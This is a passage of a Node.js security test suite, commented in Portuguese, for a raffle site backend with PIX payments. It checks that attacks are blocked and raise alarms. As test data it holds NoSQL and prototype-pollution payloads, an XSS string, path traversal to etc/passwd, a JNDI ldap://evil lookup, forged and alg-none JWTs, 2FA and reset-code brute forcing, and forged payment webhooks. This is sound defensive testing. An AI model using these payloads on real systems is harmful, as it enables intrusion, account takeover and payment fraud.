// Bateria de ATAQUES contra o backend.  Uso (na pasta backend):  npm run test:security
// Roda com um MongoDB EM MEMÓRIA e um gateway PIX falso: não toca o banco real, não
// manda e-mail de verdade e não chama a AlphaHub. Confere que cada porta está
// fechada E que cada tentativa dispara o alarme do painel (Segurança).
// Rode de novo sempre que mexer em login, senha, pagamento, sorteio ou segurança.
'use strict';
const path = require('path');
const os = require('os');
const fs = require('fs');
const http = require('http');
const crypto = require('crypto');
const { spawnSync } = require('child_process');

const BACKEND = path.join(__dirname, '..');
const need = (p) => require(path.join(BACKEND, p));
// Pasta vazia como diretório atual: o backend/.env (com os segredos reais) NÃO é carregado
const SCRATCH = fs.mkdtempSync(path.join(os.tmpdir(), 'cotaaki-teste-'));
process.chdir(SCRATCH);

const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
const results = [];
async function test(name, fn) {
    try {
        await fn();
        results.push(['OK', name]);
        console.log(`✔ ${name}`);
    } catch (error) {
        results.push(['FALHOU', name, error.message]);
        console.log(`✘ ${name}\n    ${String(error.stack || error.message).split('\n').slice(0, 4).join('\n    ')}`);
    }
}
const ok = (cond, msg) => { if (!cond) throw new Error(msg); };

function makeCpf(seed) {
    const n = String(seed).padStart(9, '7').slice(-9).split('').map(Number);
    const dv = (len) => { let s = 0; for (let i = 0; i < len; i += 1) s += n[i] * (len + 1 - i); const r = (s * 10) % 11; return r === 10 ? 0 : r; };
    n.push(dv(9)); n.push(dv(10));
    return n.join('');
}

(async () => {
    // ---------- Banco em memória (replica set: o sistema usa transações) ----------
    // Mesmo MongoDB do "npm run dev:db" (baixado uma vez, ~600 MB, e reaproveitado)
    const { MongoMemoryReplSet, MongoBinary } = require('mongodb-memory-server-core');
    const rs = await MongoMemoryReplSet.create({ replSet: { count: 1, storageEngine: 'wiredTiger' }, binary: { systemBinary: await MongoBinary.getPath() } });

    // ---------- Gateway PIX falso (AlphaHub e PushinPay) ----------
    let txN = 0;
    // PushinPay falsa: cobranças criadas, situação de cada uma, consultas recebidas
    const pp = { cashIns: [], tx: new Map(), getHits: 0, suspended: false, lastAuth: '' };
    // Efí falsa: token, cobranças (txid → situação), remoções e falha forçada
    const efi = { tokens: 0, basic: '', puts: [], cob: new Map(), patches: [], getHits: 0, fail: false, down: false, delayPut: 0 };
    const gateway = http.createServer((rq, rsp) => {
        let b = '';
        rq.on('data', (c) => { b += c; });
        rq.on('end', () => {
            rsp.setHeader('Content-Type', 'application/json');
            if (rq.method === 'POST' && rq.url === '/api/pix/cashIn') {
                pp.lastAuth = rq.headers.authorization || '';
                if (pp.suspended) {
                    rsp.statusCode = 400;
                    return rsp.end(JSON.stringify({ error: 'Vendas suspensas: contas abertas a partir de 01/12/2026 precisam ser nominais para receber pagamentos.' }));
                }
                const p = JSON.parse(b || '{}');
                txN += 1;
                const id = `9c29870c-0000-4000-8000-${String(txN).padStart(12, '0')}`;
                pp.cashIns.push(p);
                pp.tx.set(id, { status: 'created', value: p.value });
                return rsp.end(JSON.stringify({ id, qr_code: `EMV-PP-${txN}`, status: 'created', value: p.value, qr_code_base64: 'data:image/png;base64,iVBORw0KGgo=', webhook_url: p.webhook_url || null }));
            }
            // ----- Efí -----
            if (rq.method === 'POST' && rq.url === '/oauth/token') {
                efi.tokens += 1;
                efi.basic = rq.headers.authorization || '';
                return rsp.end(JSON.stringify({ access_token: `tok-${efi.tokens}`, token_type: 'Bearer', expires_in: 3600, scope: 'cob.read cob.write pix.read webhook.read webhook.write' }));
            }
            const efiCob = rq.url.match(/^\/v2\/cob\/([a-zA-Z0-9]+)$/);
            if (efiCob) {
                const txid = efiCob[1];
                if (efi.down) { rsp.statusCode = 503; return rsp.end('{}'); }
                if (rq.method === 'PUT') {
                    if (efi.fail) { rsp.statusCode = 400; return rsp.end(JSON.stringify({ nome: 'chave_invalida', mensagem: 'A chave informada não pertence ao recebedor' })); }
                    if (efi.cob.has(txid)) { rsp.statusCode = 409; return rsp.end(JSON.stringify({ nome: 'txid_duplicado', mensagem: 'Campo txid informado já foi utilizado em outra cobrança' })); }
                    const p = JSON.parse(b || '{}');
                    efi.puts.push({ txid, body: p, auth: rq.headers.authorization });
                    efi.cob.set(txid, { status: 'ATIVA', valor: p.valor.original, pix: [] });
                    const answer = JSON.stringify({ txid, status: 'ATIVA', valor: p.valor, chave: p.chave, loc: { id: 1 }, pixCopiaECola: `EMV-EFI-${txid}` });
                    const wait = efi.delayPut;
                    efi.delayPut = 0;
                    return setTimeout(() => rsp.end(answer), wait);
                }
                const c = efi.cob.get(txid);
                if (!c) { rsp.statusCode = 404; return rsp.end(JSON.stringify({ nome: 'cobranca_nao_encontrada' })); }
                if (rq.method === 'GET') { efi.getHits += 1; return rsp.end(JSON.stringify({ txid, status: c.status, valor: { original: c.valor }, pix: c.pix })); }
                if (rq.method === 'PATCH') {
                    efi.patches.push(txid);
                    if (c.status === 'CONCLUIDA') { rsp.statusCode = 400; return rsp.end(JSON.stringify({ nome: 'cobranca_nao_pode_ser_alterada' })); }
                    c.status = JSON.parse(b || '{}').status || c.status;
                    return rsp.end(JSON.stringify({ txid, status: c.status }));
                }
            }
            const ppGet = rq.method === 'GET' && rq.url.match(/^\/api\/transactions\/(.+)$/);
            if (ppGet) {
                pp.getHits += 1;
                const t = pp.tx.get(decodeURIComponent(ppGet[1]));
                if (!t) { rsp.statusCode = 404; return rsp.end('[]'); }
                return rsp.end(JSON.stringify({ id: ppGet[1], status: t.status, value: String(t.value) }));
            }
            if (rq.method === 'POST' && rq.url === '/api/pix') {
                const p = JSON.parse(b || '{}');
                txN += 1;
                return rsp.end(JSON.stringify({ success: true, data: { id: `tx_test_${txN}`, amount: p.amount, pix: { qrCode: { emv: `EMV-${txN}`, image: null } } } }));
            }
            const m = rq.url.match(/^\/api\/pix\/transactions\/(.+)$/);
            if (m) return rsp.end(JSON.stringify({ success: true, data: { id: m[1], status: 'pending', amount: 0 } }));
            rsp.statusCode = 404;
            return rsp.end('{}');
        });
    });
    await new Promise((r) => gateway.listen(0, '127.0.0.1', r));

    Object.assign(process.env, {
        NODE_ENV: 'test',
        MONGO_URI: rs.getUri('rifas_teste'),
        JWT_SECRET: crypto.randomBytes(32).toString('hex'),
        TOTP_ENCRYPTION_KEY: crypto.randomBytes(32).toString('hex'),
        ALPHAHUB_WEBHOOK_SECRET: `whsec_${crypto.randomBytes(16).toString('hex')}`,
        ALPHAHUB_SECRET_KEY: 'sk_test_falsa',
        ALPHAHUB_API_URL: `http://127.0.0.1:${gateway.address().port}/api`,
        // PushinPay configurada, mas os pedidos novos só vão para ela com PAYMENT_GATEWAY=pushinpay
        PUSHINPAY_TOKEN: '75717|token-de-teste',
        PUSHINPAY_API_URL: `http://127.0.0.1:${gateway.address().port}/api`,
        PUSHINPAY_WEBHOOK_TOKEN: crypto.randomBytes(24).toString('hex'),
        PAYMENT_GATEWAY: '',
        // Efí configurada (sem certificado: o servidor falso é http local)
        EFI_CLIENT_ID: 'Client_Id_teste', EFI_CLIENT_SECRET: 'Client_Secret_teste',
        EFI_PIX_KEY: '2c3c7441-b91e-4982-3c25-6105581e18ae',
        EFI_API_URL: `http://127.0.0.1:${gateway.address().port}`,
        EFI_WEBHOOK_TOKEN: crypto.randomBytes(24).toString('hex'),
        REQUIRE_ADMIN_2FA: 'true',
        SMTP_HOST: '', SMTP_USER: '', SMTP_PASS: '',
        TURNSTILE_SECRET_KEY: '',
        TRUST_PROXY: '1',
        SECURITY_ALERT_EMAIL: '',
    });

    const mongoose = require('mongoose');
    const app = need('server.js');
    await mongoose.connect(process.env.MONGO_URI);
    for (const m of Object.values(mongoose.models)) await m.init();

    const User = need('models/User');
    const Raffle = need('models/Raffle');
    const Quota = need('models/Quota');
    const Order = need('models/Order');
    const RateLimit = need('models/RateLimit');
    const SecurityAlert = need('models/SecurityAlert');
    const totp = need('utils/totp');
    const jwt = require('jsonwebtoken');

    const server = app.listen(0, '127.0.0.1');
    await new Promise((r) => server.once('listening', r));
    const BASE = `http://127.0.0.1:${server.address().port}`;

    let ipN = 0;
    const newIp = () => { ipN += 1; return `198.51.${Math.floor(ipN / 250)}.${(ipN % 250) + 1}`; };

    async function call(method, url, { body, token, ip, raw, headers = {} } = {}) {
        const h = { 'X-Forwarded-For': ip || newIp(), ...headers };
        if (token) h.Authorization = `Bearer ${token}`;
        let payload;
        if (raw !== undefined) { payload = raw; h['Content-Type'] = 'application/json'; }
        else if (body !== undefined) { payload = JSON.stringify(body); h['Content-Type'] = 'application/json'; }
        const res = await fetch(BASE + url, { method, headers: h, body: payload });
        let data = null;
        try { data = await res.json(); } catch { /* sem JSON */ }
        return { status: res.status, data, headers: res.headers };
    }
    async function alertOf(type, filter = {}, timeout = 4000) {
        const end = Date.now() + timeout;
        while (Date.now() < end) {
            const a = await SecurityAlert.findOne({ type, ...filter }).sort({ lastAt: -1 }).lean();
            if (a) return a;
            await sleep(40);
        }
        throw new Error(`alarme "${type}" não apareceu (${JSON.stringify(filter)})`);
    }
    const clearLimits = () => RateLimit.deleteMany({});

    // ---------- Dados ----------
    const ADMIN_PW = 'SenhaAdminForte2026';
    const secret = totp.generateSecret();
    const admin = await User.create({
        name: 'Admin Teste', email: 'admin@teste.com.br', phone: '11999990000', password: ADMIN_PW,
        isAdmin: true, totpEnabled: true, totpSecret: totp.encrypt(secret),
    });
    // Código atual do autenticador (o teste libera o "último código usado" para poder repetir)
    const code = async () => {
        await User.updateOne({ _id: admin._id }, { $set: { totpLastStep: -1 } });
        return totp.hotp(totp.base32Decode(secret), totp.currentStep());
    };
    const wrongCode = async () => {
        const right = await code();
        return right === '000000' ? '111111' : '000000';
    };
    async function panelLogin(password = ADMIN_PW, ip = newIp()) {
        const r = await call('POST', '/api/auth/login', { ip, body: { email: admin.email, password, panel: 'admin', code: await code() } });
        ok(r.status === 200 && r.data.data && r.data.data.token, `login do painel falhou: ${r.status} ${JSON.stringify(r.data)}`);
        return r.data.data.token;
    }

    // =====================================================================
    console.log('\n== 1. Iscas e varredura ==');
    await test('GET /.env → 404 e alarme "varredura"', async () => {
        const ip = newIp();
        const r = await call('GET', '/.env', { ip });
        ok(r.status === 404, `status ${r.status}`);
        await alertOf('varredura', { ip });
    });
    await test('GET /wp-login.php e /.git/config → 404', async () => {
        ok((await call('GET', '/wp-login.php')).status === 404, 'wp-login');
        ok((await call('GET', '/.git/config')).status === 404, '.git');
    });
    await test('Rota de admin falsa /api/admin/login → 404 e alarme "isca" (alto)', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/admin/login', { ip, body: { email: 'a@b.com', password: 'x' } });
        ok(r.status === 404, `status ${r.status}`);
        const a = await alertOf('isca', { ip });
        ok(a.severity === 'alto', a.severity);
    });
    await test('Rotas legítimas não caem na isca (/admin, /admin.js com no-cache, /api/health)', async () => {
        ok((await call('GET', '/admin')).status === 200, '/admin');
        const js = await call('GET', '/admin.js');
        ok(js.status === 200 && /no-cache/.test(js.headers.get('cache-control') || ''), `admin.js ${js.status} ${js.headers.get('cache-control')}`);
        ok((await call('GET', '/api/health')).status === 200, 'health');
    });

    console.log('\n== 2. Injeções (bloqueadas antes de chegar ao sistema) ==');
    await test('Login com {"$ne": null} (NoSQL) → 400 e alarme', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/auth/login', { ip, body: { email: { $ne: null }, password: 'x' } });
        ok(r.status === 400 && /segurança/.test(r.data.message), `${r.status} ${JSON.stringify(r.data)}`);
        await alertOf('injecao_nosql', { ip });
    });
    await test('Query ?q[$ne]=1 → 400 e alarme', async () => {
        const ip = newIp();
        const r = await call('GET', '/api/customers?q[$ne]=1', { ip });
        ok(r.status === 400, `status ${r.status}`);
        await alertOf('injecao_nosql', { ip });
    });
    await test('__proto__ no JSON → 400 e alarme "poluicao_prototipo"', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/auth/login', { ip, raw: '{"email":"a@b.com","password":"x","__proto__":{"isAdmin":true}}' });
        ok(r.status === 400, `status ${r.status}`);
        await alertOf('poluicao_prototipo', { ip });
    });
    await test('E-mail <svg/onload=...>@x.co no cadastro → 400 e alarme "xss"', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/auth/register', { ip, body: { name: 'Ze Teste', email: '<svg/onload=alert(1)>@x.co', phone: '11988887777', cpf: makeCpf(123456789), password: 'SenhaBoaDemais9' } });
        ok(r.status === 400, `status ${r.status}`);
        await alertOf('xss', { ip });
    });
    await test('Path traversal ..%2f..%2fetc%2fpasswd → 400 e alarme', async () => {
        const ip = newIp();
        const r = await call('GET', '/api/raffles/..%2f..%2fetc%2fpasswd', { ip });
        ok(r.status === 400, `status ${r.status}`);
        await alertOf('path_traversal', { ip });
    });
    await test('JNDI ${jndi:ldap://...} → 400 e alarme', async () => {
        const ip = newIp();
        const r = await call('GET', `/api/raffles?x=${encodeURIComponent('${jndi:ldap://evil/a}')}`, { ip });
        ok(r.status === 400, `status ${r.status}`);
        await alertOf('injecao_comando', { ip });
    });
    await test('Cadastro mandando isAdmin:true → 400 e alarme "campo_proibido"', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/auth/register', { ip, body: { name: 'Ze Teste', email: 'ze@teste.com', phone: '11988887777', cpf: makeCpf(223456789), password: 'SenhaBoaDemais9', isAdmin: true } });
        ok(r.status === 400, `status ${r.status}`);
        await alertOf('campo_proibido', { ip });
        ok(!(await User.exists({ email: 'ze@teste.com' })), 'conta foi criada!');
    });
    await test('E-mail novo com aspas/parênteses é recusado (regra nova)', async () => {
        const r = await call('POST', '/api/auth/register', { body: { name: 'Ze Teste', email: 'ze"x"@teste.com', phone: '11988887777', cpf: makeCpf(323456789), password: 'SenhaBoaDemais9' } });
        ok(r.status === 400 && /E-mail inválido/.test(r.data.message), `${r.status} ${JSON.stringify(r.data)}`);
    });

    console.log('\n== 3. Uso normal NÃO é bloqueado ==');
    let customerToken;
    const CUSTOMER_PW = 'MinhaSenhaBoa2026';
    await test("Cadastro normal (nome com apóstrofo, e-mail com +) → 201", async () => {
        const r = await call('POST', '/api/auth/register', { body: { name: "Ana D'Ávila Souza", email: 'ana.souza+rifa@exemplo.com.br', phone: '11987654321', cpf: makeCpf(456789123), password: CUSTOMER_PW } });
        ok(r.status === 201, `${r.status} ${JSON.stringify(r.data)}`);
        customerToken = r.data.data.token;
        const decoded = jwt.decode(customerToken);
        ok(decoded.scope === 'site' && decoded.isAdmin === false, JSON.stringify(decoded));
    });
    await test('Nome com caractere invisível de inversão (U+202E) é limpo', async () => {
        const r = await call('POST', '/api/auth/register', { body: { name: 'Bob \u202Esuxeh\u200B Silva', email: 'bob.silva@exemplo.com', phone: '11987654322', cpf: makeCpf(556789123), password: 'OutraSenhaBoa2026' } });
        ok(r.status === 201, `${r.status} ${JSON.stringify(r.data)}`);
        const u = await User.findOne({ email: 'bob.silva@exemplo.com' });
        ok(u.name === 'Bob suxeh Silva', JSON.stringify(u.name));
    });
    await test('Fale conosco com "<", "R$" e aspas → 201 (texto comum passa)', async () => {
        const r = await call('POST', '/api/support', { token: customerToken, body: { name: "Ana D'Ávila Souza", email: 'ana.souza+rifa@exemplo.com.br', subject: 'pagamento', message: 'Olá, paguei R$ 10 < 20 e a minha <cota> sumiu? "Obrigado" pela ajuda!' } });
        ok(r.status === 201, `${r.status} ${JSON.stringify(r.data)}`);
    });

    console.log('\n== 4. Tokens e acesso ao painel ==');
    const customer = await User.findOne({ email: 'ana.souza+rifa@exemplo.com.br' });
    await test('Token assinado com segredo errado → 401 e alarme "token_forjado"', async () => {
        const ip = newIp();
        const fake = jwt.sign({ id: customer._id, isAdmin: true, scope: 'admin', mfa: true }, 'segredo-chutado');
        const r = await call('GET', '/api/auth/me', { ip, token: fake });
        ok(r.status === 401, `status ${r.status}`);
        await alertOf('token_forjado', { ip });
    });
    await test('Token com alg "none" → 401 e alarme', async () => {
        const ip = newIp();
        const enc = (o) => Buffer.from(JSON.stringify(o)).toString('base64url');
        const fake = `${enc({ alg: 'none', typ: 'JWT' })}.${enc({ id: String(admin._id), isAdmin: true, scope: 'admin', mfa: true })}.`;
        const r = await call('GET', '/api/admin/stats', { ip, token: fake });
        ok(r.status === 401, `status ${r.status}`);
        await alertOf('token_forjado', { ip });
    });
    await test('Cliente chamando /api/admin/stats → 403 e alarme "acesso_admin_negado"', async () => {
        const ip = newIp();
        const r = await call('GET', '/api/admin/stats', { ip, token: customerToken });
        ok(r.status === 403, `status ${r.status}`);
        await alertOf('acesso_admin_negado', { ip });
    });
    await test('Cliente tentando entrar pelo PAINEL → 403 sem token e alarme', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/auth/login', { ip, body: { email: customer.email, password: CUSTOMER_PW, panel: 'admin' } });
        ok(r.status === 403 && !(r.data.data && r.data.data.token), `${r.status} ${JSON.stringify(r.data)}`);
        await alertOf('painel_conta_cliente', { ip });
    });
    let siteAdminToken;
    await test('Admin entra pelo SITE: token "site" NÃO abre o painel (401 + alarme)', async () => {
        const ip = newIp();
        const step1 = await call('POST', '/api/auth/login', { ip, body: { email: admin.email, password: ADMIN_PW } });
        ok(step1.status === 200 && step1.data.needs2fa, `passo 1: ${step1.status} ${JSON.stringify(step1.data)}`);
        const step2 = await call('POST', '/api/auth/login', { ip, body: { email: admin.email, password: ADMIN_PW, code: await code() } });
        ok(step2.status === 200, `passo 2: ${step2.status} ${JSON.stringify(step2.data)}`);
        siteAdminToken = step2.data.data.token;
        ok(jwt.decode(siteAdminToken).scope === 'site', 'escopo deveria ser site');
        const r = await call('GET', '/api/admin/stats', { ip, token: siteAdminToken });
        ok(r.status === 401, `status ${r.status}`);
        await alertOf('token_admin_fora_do_painel', { ip });
    });
    await test('Senha do admin certa + código 2FA errado → 401 e alarme ALTO; login certo depois (mesmo IP) rebaixa para médio', async () => {
        const ip = newIp();
        const bad = await call('POST', '/api/auth/login', { ip, body: { email: admin.email, password: ADMIN_PW, panel: 'admin', code: await wrongCode() } });
        ok(bad.status === 401 && bad.data.needs2fa, `${bad.status} ${JSON.stringify(bad.data)}`);
        const a = await alertOf('codigo_2fa_errado', { ip });
        ok(a.severity === 'alto', `gravidade ${a.severity}`);
        await panelLogin(ADMIN_PW, ip);
        await sleep(300);
        const after = await SecurityAlert.findById(a._id).lean();
        ok(after.severity === 'medio' && /provavelmente foi você/.test(after.note), JSON.stringify(after));
    });
    await test('3 códigos 2FA errados seguidos → alarme sobe para CRÍTICO', async () => {
        const ip = newIp();
        for (let i = 0; i < 3; i += 1) {
            await call('POST', '/api/auth/login', { ip, body: { email: admin.email, password: ADMIN_PW, panel: 'admin', code: await wrongCode() } });
        }
        // Somar e subir a gravidade são duas gravações: espera o crítico aparecer
        const a = await alertOf('codigo_2fa_errado', { ip, severity: 'critico' });
        ok(a.count >= 3 && a.severity === 'critico', `count ${a.count} gravidade ${a.severity}`);
        await clearLimits();
    });
    await test('3 códigos 2FA errados vindos de IPs DIFERENTES → também vira CRÍTICO', async () => {
        await clearLimits();
        const ips = [newIp(), newIp(), newIp()];
        for (const ip of ips) await call('POST', '/api/auth/login', { ip, body: { email: admin.email, password: ADMIN_PW, panel: 'admin', code: await wrongCode() } });
        ok((await alertOf('codigo_2fa_errado', { ip: ips[0] })).severity === 'alto', 'o 1º deveria ser alto');
        const third = await alertOf('codigo_2fa_errado', { ip: ips[2] });
        ok(third.severity === 'critico', `3º ficou ${third.severity}`);
        await clearLimits();
    });
    let panelToken;
    await test('Login pelo painel com senha + 2FA → token "admin" com mfa; painel abre', async () => {
        panelToken = await panelLogin();
        const d = jwt.decode(panelToken);
        ok(d.scope === 'admin' && d.mfa === true, JSON.stringify(d));
        ok((await call('GET', '/api/admin/stats', { token: panelToken })).status === 200, 'stats');
    });
    await test('Senha errada no admin → alarme "senha_errada_admin"', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/auth/login', { ip, body: { email: admin.email, password: 'chute-errado-123', panel: 'admin' } });
        ok(r.status === 401, `status ${r.status}`);
        await alertOf('senha_errada_admin', { ip });
        await clearLimits();
    });

    console.log('\n== 5. Controle da quantidade de trocas de senha ==');
    await test('Cliente: 3 trocas por dia passam, a 4ª é bloqueada (429) e vira alarme', async () => {
        let token = customerToken;
        let current = CUSTOMER_PW;
        for (let i = 1; i <= 3; i += 1) {
            const next = `NovaSenhaCliente${i}x2026`;
            const r = await call('PUT', '/api/auth/me/password', { token, body: { currentPassword: current, newPassword: next } });
            ok(r.status === 200, `troca ${i}: ${r.status} ${JSON.stringify(r.data)}`);
            token = r.data.data.token;
            current = next;
        }
        const ip = newIp();
        const fourth = await call('PUT', '/api/auth/me/password', { ip, token, body: { currentPassword: current, newPassword: 'MaisUmaSenha2026x' } });
        ok(fourth.status === 429, `4ª troca: ${fourth.status} ${JSON.stringify(fourth.data)}`);
        const a = await alertOf('limite_troca_senha', { ip });
        ok(a.severity === 'medio', a.severity);
        customerToken = token;
    });
    await clearLimits();
    let adminPw = ADMIN_PW;
    await test('Admin: trocar a senha SEM o código 2FA → pede o código (needs2fa)', async () => {
        const r = await call('PUT', '/api/auth/me/password', { token: panelToken, body: { currentPassword: adminPw, newPassword: 'NovaSenhaChefe2026A' } });
        ok(r.status === 400 && r.data.needs2fa === true, `${r.status} ${JSON.stringify(r.data)}`);
    });
    await test('Admin: senha nova fraca (sem maiúscula) é recusada', async () => {
        const r = await call('PUT', '/api/auth/me/password', { token: panelToken, body: { currentPassword: adminPw, newPassword: 'senhafracademais2026', totpCode: await code() } });
        ok(r.status === 400 && /maiúscula/.test(r.data.message), `${r.status} ${JSON.stringify(r.data)}`);
    });
    await test('Admin: código 2FA errado na troca → 400 e alarme', async () => {
        const ip = newIp();
        const r = await call('PUT', '/api/auth/me/password', { ip, token: panelToken, body: { currentPassword: adminPw, newPassword: 'NovaSenhaChefe2026A', totpCode: await wrongCode() } });
        ok(r.status === 400 && r.data.needs2fa, `${r.status} ${JSON.stringify(r.data)}`);
        await alertOf('codigo_2fa_errado', { ip });
    });
    await test('Admin: 2 trocas com senha+2FA passam (alarme + token do painel novo); a 3ª no dia → 429 CRÍTICO', async () => {
        for (let i = 1; i <= 2; i += 1) {
            const next = `NovaSenhaChefe${i}x2026`;
            const r = await call('PUT', '/api/auth/me/password', { token: panelToken, body: { currentPassword: adminPw, newPassword: next, totpCode: await code() } });
            ok(r.status === 200, `troca ${i}: ${r.status} ${JSON.stringify(r.data)}`);
            panelToken = r.data.data.token;
            adminPw = next;
            ok(jwt.decode(panelToken).scope === 'admin', 'token novo perdeu o escopo do painel');
        }
        await alertOf('senha_admin_alterada');
        ok((await call('GET', '/api/admin/stats', { token: panelToken })).status === 200, 'token novo não abre o painel');
        const ip = newIp();
        const third = await call('PUT', '/api/auth/me/password', { ip, token: panelToken, body: { currentPassword: adminPw, newPassword: 'NovaSenhaChefe3x2026', totpCode: await code() } });
        ok(third.status === 429, `3ª troca: ${third.status} ${JSON.stringify(third.data)}`);
        const a = await alertOf('limite_troca_senha', { ip });
        ok(a.severity === 'critico', a.severity);
    });

    console.log('\n== 6. Recuperação de senha ("Esqueci minha senha") ==');
    await clearLimits();
    const hashReset = (userId, c) => crypto.createHmac('sha256', process.env.JWT_SECRET).update(`${userId}:${c}`).digest('hex');
    const setResetCode = (userId, c) => User.updateOne({ _id: userId }, { $set: { resetCodeHash: hashReset(userId, c), resetCodeExpires: new Date(Date.now() + 15 * 60000), resetCodeAttempts: 0 } });
    await test('Pedido de recuperação da conta de admin → alarme "recuperacao_admin"', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/auth/recovery/request', { ip, body: { email: admin.email, channel: 'email' } });
        ok(r.status === 200, `status ${r.status}`);
        await alertOf('recuperacao_admin', { ip });
    });
    await test('Admin com o código do E-MAIL certo mas SEM 2FA → não troca a senha (pede o código)', async () => {
        await setResetCode(admin._id, '123456');
        const r = await call('POST', '/api/auth/recovery/reset', { body: { email: admin.email, code: '123456', newPassword: 'SenhaDoInvasor2026X' } });
        ok(r.status === 400 && r.data.needs2fa, `${r.status} ${JSON.stringify(r.data)}`);
        const u = await User.findById(admin._id).select('+password');
        ok(await u.matchPassword(adminPw), 'a senha do admin mudou!');
    });
    await test('Admin com o código do e-mail certo + 2FA ERRADO → bloqueado e alarme CRÍTICO', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/auth/recovery/reset', { ip, body: { email: admin.email, code: '123456', newPassword: 'SenhaDoInvasor2026X', totpCode: await wrongCode() } });
        ok(r.status === 400, `${r.status} ${JSON.stringify(r.data)}`);
        const a = await alertOf('recuperacao_admin_sem_2fa', { ip });
        ok(a.severity === 'critico', a.severity);
    });
    await test('Corrida: 25 códigos errados AO MESMO TEMPO testam no máximo 5', async () => {
        const bob = await User.findOne({ email: 'bob.silva@exemplo.com' });
        await setResetCode(bob._id, '654321');
        const tries = Array.from({ length: 25 }, (_, i) => call('POST', '/api/auth/recovery/reset', { body: { email: bob.email, code: String(100000 + i), newPassword: 'SenhaNovaDoBob2026' } }));
        await Promise.all(tries);
        const after = await User.findById(bob._id).select('+resetCodeAttempts');
        ok(after.resetCodeAttempts === 5, `tentativas gravadas: ${after.resetCodeAttempts}`);
        const right = await call('POST', '/api/auth/recovery/reset', { body: { email: bob.email, code: '654321', newPassword: 'SenhaNovaDoBob2026' } });
        ok(right.status === 400, `o código certo ainda funcionou depois de 5 erros: ${right.status}`);
        await alertOf('codigo_recuperacao_forca_bruta', { userId: bob._id });
    });
    await test('Cliente com código certo troca a senha e já entra (token "site")', async () => {
        const bob = await User.findOne({ email: 'bob.silva@exemplo.com' });
        await setResetCode(bob._id, '777888');
        const r = await call('POST', '/api/auth/recovery/reset', { body: { email: bob.email, code: '777888', newPassword: 'SenhaNovaDoBob2026' } });
        ok(r.status === 200 && r.data.data && jwt.decode(r.data.data.token).scope === 'site', `${r.status} ${JSON.stringify(r.data)}`);
    });

    console.log('\n== 7. Troca de e-mail ==');
    await clearLimits();
    await test('Pedir código de troca de e-mail: 5 por hora; o 6º → 429 e alarme', async () => {
        const ip = newIp();
        let last;
        for (let i = 1; i <= 6; i += 1) {
            last = await call('PUT', '/api/auth/me', { ip, token: customerToken, body: { email: `destino${i}@exemplo.com`, currentPassword: 'NovaSenhaCliente3x2026' } });
            if (i <= 5) ok(last.status === 200, `pedido ${i}: ${last.status} ${JSON.stringify(last.data)}`);
        }
        ok(last.status === 429, `6º pedido: ${last.status} ${JSON.stringify(last.data)}`);
        await alertOf('limite_codigo_email', { ip });
    });
    await test('Corrida: 20 códigos de e-mail errados ao mesmo tempo testam no máximo 5', async () => {
        await User.updateOne({ _id: customer._id }, { $set: { pendingEmail: 'novo@exemplo.com', pendingEmailCodeHash: 'x'.repeat(64), pendingEmailExpires: new Date(Date.now() + 600000), pendingEmailAttempts: 0 } });
        await Promise.all(Array.from({ length: 20 }, (_, i) => call('POST', '/api/auth/me/email/confirm', { token: customerToken, body: { code: String(200000 + i) } })));
        const after = await User.findById(customer._id).select('+pendingEmailAttempts');
        ok(after.pendingEmailAttempts === 5, `tentativas gravadas: ${after.pendingEmailAttempts}`);
    });

    console.log('\n== 8. Pagamento ==');
    await test('Webhook com assinatura falsa → 401 e alarme CRÍTICO', async () => {
        const ip = newIp();
        const r = await call('POST', '/api/payment/webhook', { ip, headers: { 'X-Webhook-Signature': 'a'.repeat(64) }, body: { order: { transaction_code: 'tx_qualquer', status: 'approved', amount: '999' } } });
        ok(r.status === 401, `status ${r.status}`);
        const a = await alertOf('webhook_forjado', { ip });
        ok(a.severity === 'critico', a.severity);
    });

    console.log('\n== 8b. Pagamento PushinPay (gateway novo) ==');
    await clearLimits();
    panelToken = await panelLogin(adminPw);
    const PP_HOOK = '/api/payment/webhook/pushinpay';
    const ppToken = process.env.PUSHINPAY_WEBHOOK_TOKEN;
    const ppPost = (body, { query = '', headers = {}, form = false, ip } = {}) => {
        if (!form) return call('POST', `${PP_HOOK}${query}`, { body, headers, ip });
        return fetch(`${BASE}${PP_HOOK}${query}`, {
            method: 'POST',
            headers: { 'Content-Type': 'application/x-www-form-urlencoded', 'X-Forwarded-For': ip || newIp(), ...headers },
            body: new URLSearchParams(body).toString(),
        }).then(async (res) => ({ status: res.status, data: await res.json().catch(() => null) }));
    };
    const ppCustomer = async (seed, name) => {
        const reg = await call('POST', '/api/auth/register', { body: { name, email: `pp${seed}@exemplo.com`, phone: `2198877${String(seed).padStart(4, '0')}`, cpf: makeCpf(555000 + seed), password: `SenhaForte${seed}!Pp` } });
        ok(reg.status === 201, `cadastro ${reg.status} ${JSON.stringify(reg.data)}`);
        return reg.data.data.token;
    };
    const ppFd = new FormData();
    ppFd.append('title', 'Rifa PushinPay'); ppFd.append('pricePerQuota', '1'); ppFd.append('totalQuotas', '100');
    ppFd.append('federalContest', '6124'); ppFd.append('drawDate', new Date(Date.now() + 86400000).toISOString());
    const ppRaffleRes = await fetch(`${BASE}/api/admin/create-raffle`, { method: 'POST', headers: { Authorization: `Bearer ${panelToken}`, 'X-Forwarded-For': newIp() }, body: ppFd });
    const ppRaffleId = (await ppRaffleRes.json()).data.id;
    await call('PATCH', `/api/raffles/${ppRaffleId}/toggle`, { token: panelToken });
    const ppA = await ppCustomer(1, 'Paula Pagadora');
    const ppB = await ppCustomer(2, 'Bruno AlphaHub');
    const ppC = await ppCustomer(3, 'Caio Suspenso');
    let ppOrder;
    let alphaOrder;

    await test('PushinPay: aviso SEM o segredo → 401 e alarme CRÍTICO (ninguém "confirma" PIX que não pagou)', async () => {
        const ip = newIp();
        const r = await ppPost({ id: 'qualquer', status: 'paid', value: 999999 }, { ip });
        ok(r.status === 401, `status ${r.status}`);
        const a = await alertOf('webhook_forjado', { ip });
        ok(a.severity === 'critico' && /PushinPay/.test(a.detail), JSON.stringify(a));
    });
